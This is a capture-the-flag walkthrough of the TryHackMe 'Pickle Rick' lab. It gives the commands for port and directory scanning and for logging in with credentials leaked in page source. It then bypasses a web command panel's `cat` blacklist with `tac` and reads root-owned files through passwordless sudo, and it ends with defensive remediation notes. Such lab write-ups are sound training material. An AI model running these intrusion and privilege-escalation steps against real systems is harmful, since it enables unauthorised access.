# TryHackMe: Pickle Rick

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/picklerick) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Topics** | Web Enumeration, Filter Bypass, Command Execution, `sudo` Misconfiguration |
| **Tools** | `nmap`, `gobuster`, Browser DevTools (`View Source`) |

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Web & Source Code Enumeration](#2-web--source-code-enumeration)
3. [Command Panel Filter Bypass](#3-command-panel-filter-bypass)
4. [Privilege Escalation (`sudo -l`)](#4-privilege-escalation-sudo--l)
5. [Remediation & Defensive Notes](#5-remediation--defensive-notes)

---

## 1. Reconnaissance

Scan `<TARGET_IP>` to enumerate open ports:

```bash
nmap -sC -sV -T4 -oN picklerick.nmap <TARGET_IP>
```

| Port | State | Service | Notes |
|---|---|---|---|
| `22/tcp` | Open | SSH | `OpenSSH 7.2p2` |
| `80/tcp` | Open | HTTP | `Apache httpd 2.4.18` |

---

## 2. Web & Source Code Enumeration

1. Inspect the homepage HTML source (`Ctrl+U` or `curl -s http://<TARGET_IP>`). An HTML comment exposes a username:
   ```html
   <!-- Note to self, remember username! Username: R1ckRul3s -->
   ```

2. Check `http://<TARGET_IP>/robots.txt`, which contains a single string:
   ```text
   Wubbalubbadubdub
   ```

3. Run `gobuster` with PHP and text extensions to locate hidden endpoints:
   ```bash
   gobuster dir -u http://<TARGET_IP> -x php,txt,html -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 40
   ```
   Discovered paths include **`/login.php`** and **`/portal.php`**.

4. Authenticate at `/login.php` with `R1ckRul3s` / `Wubbalubbadubdub`, which redirects to the command execution panel on `/portal.php`.

---

## 3. Command Panel Filter Bypass

Listing the current directory via the command panel:

```bash
ls -la
```

Reveals `Sup3rS3cretPickl3Ingred.txt` and `clue.txt`. Attempting `cat Sup3rS3cretPickl3Ingred.txt` triggers an error because `cat` (and several file-reading commands) are blacklisted.

Bypass the command filter using alternative Unix utilities such as `tac`, `less`, `more`, `head`, or `strings`:

1. **First Ingredient:**
   ```bash
   tac Sup3rS3cretPickl3Ingred.txt
   ```
   ```text
   [Redacted: 1st ingredient]
   ```

2. **Second Ingredient:**
   Check `clue.txt` (`tac clue.txt`), which hints to search around the filesystem. Enumerate `/home`:
   ```bash
   ls -la /home/rick
   tac "/home/rick/second ingredients"
   ```
   ```text
   [Redacted: 2nd ingredient]
   ```

---

## 4. Privilege Escalation (`sudo -l`)

Check `sudo` permissions for `www-data` directly in the command panel (or after spawning a bash reverse shell):

```bash
sudo -l
```

Output shows unrestricted passwordless `sudo`:

```text
User www-data may run the following commands on ip-...:
    (ALL) NOPASSWD: ALL
```

Read the **Third Ingredient** from `/root`:

```bash
sudo ls -la /root
sudo tac /root/3rd.txt
```

```text
[Redacted: 3rd ingredient]
```

---

## 5. Remediation & Defensive Notes

* **Never Expose Credentials in Source or `robots.txt`:** Strip developer notes from production HTML and never store passwords or hints in web-accessible files.
* **Avoid Arbitrary Command Panels & Blacklist Filters:** Blacklisting commands like `cat` is trivially bypassed (`tac`, `nl`, `awk`, `python`, `base64`). Remove shell-execution functionality from web apps altogether, or use strict parameterized APIs with zero shell interpolation.
* **Enforce Least Privilege on `sudo`:** Web server accounts (`www-data`) should never hold `(ALL) NOPASSWD: ALL` privileges.
